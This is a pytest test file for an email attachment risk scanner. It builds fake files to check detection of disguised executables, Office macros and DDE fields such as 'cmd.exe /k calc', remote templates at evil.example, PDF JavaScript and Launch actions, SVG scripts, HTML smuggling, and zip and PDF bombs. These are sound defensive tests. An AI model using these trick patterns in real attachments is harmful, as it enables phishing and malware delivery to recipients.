"""Tests for the attachment check (backend/file_risk/): every trick in a file must be caught - AND normal
files (a PDF, a Word file, a spreadsheet, photos, an invite) must stay Low. Worst cases: zip bombs, PDF bombs,
10,000+ files, broken and fake files. All test files are BUILT here - no real malware is ever used."""

import io
import socket
import struct
import time
import zipfile
import zlib
from email.message import EmailMessage

import pytest

from email_parsing.split_email import split_email

RIGHT_TO_LEFT_OVERRIDE = chr(0x202E)
WINDOWS_PROGRAM = b"MZ" + b"\0" * 58 + (64).to_bytes(4, "little") + b"PE\0\0" + b"\0" * 200
PNG = bytes.fromhex("89504E470D0A1A0A") + b"\0" * 50
JPEG = bytes.fromhex("FFD8FFE0") + b"\0" * 50
OLE = bytes.fromhex("D0CF11E0A1B11AE1") + b"\0" * 500


# ---------- building fake files ----------

def scan(*files) -> dict:
    """An email with these attachments: (name, bytes, "type/subtype")."""
    message = EmailMessage()
    message["From"] = "a@example.com"
    message["To"] = "b@example.com"
    message["Subject"] = "Files"
    message.set_content("See the attached files.")
    for name, data, content_type in files:
        maintype, subtype = content_type.split("/")
        message.add_attachment(data, maintype=maintype, subtype=subtype, filename=name)
    return split_email(message.as_bytes())


def risk_of(name: str, data: bytes, content_type: str = "application/octet-stream") -> dict:
    return scan((name, data, content_type))["files"][0]["risk"]


def codes(risk: dict) -> set[str]:
    return {reason["code"] for reason in risk["reasons"]}


def zip_of(files: dict, locked: bool = False) -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as archive:
        for name, data in files.items():
            archive.writestr(name, data)
    data = buffer.getvalue()
    return lock_zip(data) if locked else data


def lock_zip(data: bytes) -> bytes:
    """Marks every file in a ZIP as password-protected (bit 0 of the flags), as a locked ZIP has it."""
    data = bytearray(data)
    for signature, flag_at in ((b"PK\x03\x04", 6), (b"PK\x01\x02", 8)):
        at = data.find(signature)
        while at >= 0:
            flags = struct.unpack_from("<H", data, at + flag_at)[0]
            struct.pack_into("<H", data, at + flag_at, flags | 0x1)
            at = data.find(signature, at + 4)
    return bytes(data)


def relationship(kind: str, target: str) -> bytes:
    return (f'<Relationships><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/'
            f'relationships/{kind}" Target="{target}" TargetMode="External"/></Relationships>').encode()


def word_file(**extra) -> bytes:
    parts = {"[Content_Types].xml": b"<Types/>", "word/document.xml": b"<w:document><w:t>Hello</w:t></w:document>"}
    parts.update({name.replace("__", "/").replace("_dot_", "."): data for name, data in extra.items()})
    return zip_of(parts)


def pdf(body: bytes) -> bytes:
    return b"%PDF-1.7\n" + body + b"\ntrailer << /Root 1 0 R >>\n%%EOF\n"


def compressed_pdf(inside: bytes) -> bytes:
    stream = zlib.compress(inside)
    return pdf(b"3 0 obj << /Type /ObjStm /Filter /FlateDecode /Length %d >>\nstream\n" % len(stream)
               + stream + b"\nendstream\nendobj")


NORMAL_PDF = pdf(b"1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj")
NORMAL_WORD = word_file()
NORMAL_EXCEL = zip_of({"[Content_Types].xml": b"<Types/>", "xl/worksheets/sheet1.xml": b"<sheetData><c><f>SUM(A1:A3)</f></c></sheetData>"})


# ---------- the name ----------

@pytest.mark.parametrize("name, code, level", [
    ("invoice.pdf.exe", "doubleExtension", "high"),
    ("invoice.pdf                    .exe", "doubleExtension", "high"),
    ("setup.exe", "fileIsProgram", "high"),
    ("report.lnk", "fileIsProgram", "high"),
    ("page.hta", "fileIsProgram", "high"),
    (f"invoice{RIGHT_TO_LEFT_OVERRIDE}fdp.exe", "nameHidesEnding", "high"),   # SHOWS as "invoiceexe.pdf"
    ("disk.iso", "fileIsDiskImage", "high"),   # strong since 28/11/2026
        ("report.docm", "fileIsRisky", "medium"),
    ("photos.zip", "fileIsArchive", "medium"),
])
def test_dangerous_names(name, code, level):
    risk = risk_of(name, b"just some bytes")
    assert code in codes(risk) and risk["level"] == level, risk


# ---------- the real type ----------

def test_a_program_disguised_as_a_pdf():
    risk = risk_of("invoice.pdf", WINDOWS_PROGRAM, "application/pdf")
    assert risk["level"] == "high" and "disguisedProgram" in codes(risk)
    assert risk["reasons"][0]["values"]["realType"] == "Windows program (EXE)"


def test_a_program_with_no_ending():
    assert "disguisedProgram" in codes(risk_of("invoice", WINDOWS_PROGRAM))


@pytest.mark.parametrize("name, data", [("photo.jpg", zip_of({"a.txt": b"x"})), ("report.doc", b"{\\rtf1 hello}")])
def test_another_type_than_the_name_says(name, data):
    risk = risk_of(name, data)
    assert "typeMismatch" in codes(risk) and risk["level"] == "medium", risk


def test_a_program_named_as_a_program_is_only_the_name_checks_job():
    assert codes(risk_of("setup.exe", WINDOWS_PROGRAM)) == {"fileIsProgram"}


def test_text_that_starts_with_mz_is_not_a_program():
    assert risk_of("notes.txt", b"MZ is a nice name for a band" * 5, "text/plain")["level"] == "low"


# ---------- Word / Excel / PowerPoint ----------

@pytest.mark.parametrize("data, code", [
    (word_file(word__vbaProject_dot_bin=b"\0" * 100), "officeMacros"),
    (zip_of({"[Content_Types].xml": b"<Types/>", "xl/macrosheets/sheet1.xml": b"<x/>"}), "officeMacros"),   # Excel 4.0
    (word_file(word___rels__settings_dot_xml_dot_rels=relationship("attachedTemplate", "https://evil.example/t.dotm")),
     "remoteContent"),
    (word_file(word__document_dot_xml=b'<w:instrText xml:space="preserve"> DDEAUTO c:\\\\windows\\\\cmd.exe "/k calc" </w:instrText>'),
     "autoRunField"),
    (zip_of({"[Content_Types].xml": b"<Types/>", "xl/worksheets/sheet1.xml": b"<c><f>cmd|'/c calc'!A0</f></c>"}),
     "autoRunField"),
    (word_file(word__embeddings__oleObject1_dot_bin=b"\0" * 20 + b"invoice.exe\0" + b"\0" * 20), "programInside"),
    (word_file(word__embeddings__oleObject1_dot_bin=WINDOWS_PROGRAM), "programInside"),
])
def test_office_tricks(data, code):
    risk = risk_of("document.docx", data)
    assert code in codes(risk) and risk["level"] == "high", risk


def test_a_macro_document_by_name_and_inside():
    risk = risk_of("invoice.docm", word_file(word__vbaProject_dot_bin=b"\0"))
    assert {"fileIsRisky", "officeMacros"} <= codes(risk) and risk["level"] == "high"


def test_old_office_light_check():
    assert codes(risk_of("old.doc", OLE + "_VBA_PROJECT".encode("utf-16-le"))) == {"oldOfficeMacros"}
    assert codes(risk_of("locked.docx", OLE + "EncryptedPackage".encode("utf-16-le"))) >= {"lockedDocument"}
    assert risk_of("old.doc", OLE)["level"] == "low"
    assert risk_of("about.doc", OLE + "Macros".encode("utf-16-le"))["level"] == "low"     # just the word


def test_links_inside_word_files_go_to_the_links_tab():
    data = word_file(word___rels__document_dot_xml_dot_rels=relationship("hyperlink", "https://paypa1.example/login"))
    result = scan(("invoice.docx", data, "application/octet-stream"))
    link = next(link for link in result["links"] if "paypa1" in link["realUrl"])
    assert link["foundIn"][0] == {"where": "fileLink", "inFile": "invoice.docx", "detail": None} or \
        (link["foundIn"][0]["where"], link["foundIn"][0]["inFile"]) == ("fileLink", "invoice.docx")
    assert link["risk"]["level"] == "high"                         # a look-alike of PayPal - the link checks ran
    assert "linksInFile" in codes(result["files"][0]["risk"])


# ---------- PDF ----------

@pytest.mark.parametrize("data, code", [
    (pdf(b"1 0 obj << /OpenAction 2 0 R >> endobj 2 0 obj << /S /JavaScript /JS (app.alert(1)) >> endobj"), "pdfJavaScript"),
    (pdf(b"2 0 obj << /S /J#61vaScript /J#53 (x) >> endobj"), "pdfJavaScript"),             # disguised names
    (compressed_pdf(b"<< /S /JavaScript /JS (app.alert(1)) >>"), "pdfJavaScript"),          # hidden in a packed part
    (pdf(b"<< /S /Launch /F (cmd.exe) >>"), "pdfLaunch"),
    (pdf(b"<< /Type /Filespec /F (invoice.exe) /EF << /F 5 0 R >> >> 5 0 obj << /Type /EmbeddedFile >>"), "programInside"),
])
def test_pdf_tricks_are_high(data, code):
    risk = risk_of("invoice.pdf", data, "application/pdf")
    assert code in codes(risk) and risk["level"] == "high", risk


@pytest.mark.parametrize("data, code", [
    (pdf(b"<< /Type /Filespec /F (notes.txt) >> << /Type /EmbeddedFile >>"), "pdfFileInside"),
    (pdf(b"<< /S /SubmitForm /F (https://collect.example/) >>"), "pdfSendsForm"),
])
def test_pdf_warning_signs_are_medium(data, code):
    risk = risk_of("form.pdf", data, "application/pdf")
    assert code in codes(risk) and risk["level"] == "medium", risk


def test_links_inside_pdfs_are_read_with_their_escapes():
    data = pdf(b"<< /URI (https://plain.example/a) >> << /URI (https:\\/\\/escaped.example\\/b) >> "
               b"<< /URI <68747470733a2f2f6865782e6578616d706c652f> >>")
    found = {link["realUrl"] for link in scan(("links.pdf", data, "application/pdf"))["links"]}
    assert {"https://plain.example/a", "https://escaped.example/b", "https://hex.example/"} <= found


# ---------- ZIP ----------

@pytest.mark.parametrize("files, code, level", [
    ({"invoice.pdf.exe": b"x"}, "programInArchive", "high"),
    ({"docs/setup.exe": b"x"}, "programInArchive", "high"),
    ({"inner.zip": zip_of({"deeper.zip": zip_of({"run.js": b"x"})})}, "programInArchive", "high"),   # nested
    ({"disk.iso": b"x"}, "riskyFileInArchive", "high"),          # + "an archive" = 2 medium signs
])
def test_dangerous_things_inside_a_zip(files, code, level):
    risk = risk_of("files.zip", zip_of(files))
    assert code in codes(risk) and risk["level"] == level, risk


def test_a_locked_zip_is_medium_and_only_says_locked():
    risk = risk_of("payslip.zip", zip_of({"payslip.pdf": b"x"}, locked=True))
    assert risk["level"] == "medium" and codes(risk) == {"lockedArchive"}


def test_a_locked_zip_with_a_program_name_inside_is_high():
    assert risk_of("files.zip", zip_of({"invoice.exe": b"x"}, locked=True))["level"] == "high"


def test_zips_too_deep_are_noted():
    nested = zip_of({"run.txt": b"x"})
    for level in range(5):
        nested = zip_of({f"level{level}.zip": nested})
    assert "archiveTooDeep" in codes(risk_of("deep.zip", nested))


# ---------- HTML / SVG ----------

@pytest.mark.parametrize("name, data, code", [
    ("login.html", b'<html><form action="https://x.example"><input type="password" name="p"></form></html>', "fakeLoginPage"),
    ("logo.svg", b'<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><circle r="5"/></svg>', "scriptInPicture"),
    ("logo.svg", b'<svg><script>alert(1)</script></svg>', "scriptInPicture"),
    ("invoice.html", b'<html><script>var b = new Blob([atob("TVqQAAMAAAAEAAAA")]); '
                     b'location.href = URL.createObjectURL(b);</script></html>', "buildsFileInPage"),
])
def test_page_files_that_are_high(name, data, code):
    risk = risk_of(name, data, "text/html")
    assert code in codes(risk) and risk["level"] == "high", risk


def test_a_page_that_sends_you_away_is_high():
    """An HTML file whose code only sends you to another site (evade13): a file has no reason to do that."""
    risk = risk_of("open.html", b'<html><script>window.location = "https://x.example";</script></html>', "text/html")
    assert codes(risk) == {"pageSendsYouAway"} and risk["level"] == "high"


def test_a_page_that_only_hides_itself_is_medium():
    risk = risk_of("open.html", b'<html><script>document.write(unescape("%3Cp%3Ehi"));</script></html>', "text/html")
    assert codes(risk) == {"pageRunsCode"} and risk["level"] == "medium"


def test_an_archive_we_cant_open_says_so():
    risk = risk_of("order.7z", b"7z\xbc\xaf\x27\x1c\x00\x04" + b"x" * 100, "application/x-7z-compressed")
    assert codes(risk) == {"fileIsArchive", "archiveNotOpened"} and risk["level"] == "medium"


# ---------- normal files stay LOW ----------

@pytest.mark.parametrize("name, data, content_type", [
    ("report.pdf", NORMAL_PDF, "application/pdf"),
    ("notes.docx", NORMAL_WORD, "application/octet-stream"),
    ("table.xlsx", NORMAL_EXCEL, "application/octet-stream"),
    ("photo.png", PNG, "image/png"),
    ("photo.png", JPEG, "image/png"),                         # a JPEG named .png - harmless
    ("invite.ics", b"BEGIN:VCALENDAR\nEND:VCALENDAR", "text/calendar"),
    ("data.csv", b"a,b\n1,2", "text/csv"),
    ("receipt.html", b"<html><body><h1>Thanks!</h1><p>Total: $5</p></body></html>", "text/html"),
    ("old.xls", OLE, "application/vnd.ms-excel"),
])
def test_normal_files_stay_low(name, data, content_type):
    risk = risk_of(name, data, content_type)
    assert risk["level"] == "low", risk


def test_every_file_gets_a_risk_and_attached_emails_too():
    from conftest import split_sample
    for sample in ("07-forwarded-email.eml", "06-tricky-filenames.eml", "19-links-in-attachments.eml"):
        assert all("level" in file["risk"] for file in split_sample(sample)["files"])


# ---------- worst cases ----------

@pytest.mark.parametrize("name", ["broken.pdf", "broken.docx", "broken.zip", "broken.doc", "broken.html", "broken.svg"])
def test_broken_and_random_files_never_crash(name):
    for data in (b"", b"\0" * 10, b"PK\x03\x04garbage", b"PK\x05\x06" + b"\xff" * 18, b"%PDF-" + bytes(range(256)) * 50,
                 bytes.fromhex("D0CF11E0A1B11AE1"), b"stream\n" * 5000):
        assert risk_of(name, data)["level"] in ("low", "medium", "high")


def test_a_zip_bomb_inside_a_word_file_is_not_unpacked():
    bomb = word_file(word__document_dot_xml=b" " * 30_000_000)      # 30 MB of spaces, ~30 KB packed
    started = time.monotonic()
    assert "fileNotFullyChecked" in codes(risk_of("bomb.docx", bomb))   # honest: the rest wasn't read
    assert time.monotonic() - started < 5


def test_a_pdf_bomb_is_cut():
    bomb = compressed_pdf(b"\0" * 60_000_000 + b"<< /JS (x) >>")   # 60 MB unpacked - more than the limit
    started = time.monotonic()
    assert "fileNotFullyChecked" in codes(risk_of("bomb.pdf", bomb, "application/pdf"))
    assert time.monotonic() - started < 5


def test_thousands_of_files_in_a_zip_and_thousands_of_pdf_parts():
    many = zip_of({f"file{n}.txt": b"" for n in range(12_000)})
    started = time.monotonic()
    assert "tooManyFilesInArchive" in codes(risk_of("many.zip", many))
    parts = pdf(b"".join(b"%d 0 obj << >>\nstream\n" % n + zlib.compress(b"x" * 1000) + b"\nendstream\nendobj\n"
                         for n in range(5_000)))
    risk_of("parts.pdf", parts, "application/pdf")
    assert time.monotonic() - started < 8


def test_never_uses_the_internet(monkeypatch):
    def no_internet(*args, **kwargs):
        raise AssertionError("tried to use the internet")
    monkeypatch.setattr(socket, "create_connection", no_internet)
    monkeypatch.setattr(socket.socket, "connect", no_internet)
    monkeypatch.setattr(socket, "getaddrinfo", no_internet)
    assert risk_of("invoice.pdf", WINDOWS_PROGRAM, "application/pdf")["level"] == "high"


def test_a_crashing_check_does_not_break_the_scan(monkeypatch):
    import file_risk.score_files as score_files

    def broken_check(facts):
        raise RuntimeError("bug in a check")
    monkeypatch.setattr(score_files, "CHECKS", [broken_check, *score_files.CHECKS])
    assert risk_of("invoice.pdf.exe", b"x")["level"] == "high"


def test_every_file_reason_has_an_english_and_a_hebrew_text():
    import re
    from pathlib import Path
    texts = (Path(__file__).parents[2] / "frontend" / "language" / "texts.js").read_text("utf-8")
    codes_used = {"fileIsProgram", "fileIsRisky", "fileIsArchive", "doubleExtension"}
    for file in (Path(__file__).parents[1] / "file_risk").glob("*.py"):
        codes_used |= set(re.findall(r'finding\(\s*"(\w+)"', file.read_text("utf-8")))
    for code in codes_used:
        assert texts.count(f"reason{code[0].upper()}{code[1:]}:") == 2, code


def test_the_sample_emails_with_files():
    from conftest import split_sample
    risky = {file["name"]: file["risk"]["level"] for file in split_sample("21-risky-attachments.eml")["files"]}
    assert set(risky.values()) <= {"medium", "high"} and risky["payslip.zip"] == "medium"
    normal = split_sample("22-normal-attachments.eml")
    assert {file["risk"]["level"] for file in normal["files"]} == {"low"}
    assert {link["risk"]["level"] for link in normal["links"]} == {"low"}


def test_a_picture_file_that_is_a_link_is_medium():
    """evade14: an SVG "Play voicemail" button - no script, only a link."""
    svg = (b'<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">'
           b'<a xlink:href="https://x.example/play"><text>Play voicemail</text></a></svg>')
    risk = risk_of("VoiceMessage.svg", svg, "image/svg+xml")
    assert "linkInPicture" in codes(risk) and risk["level"] == "medium", risk
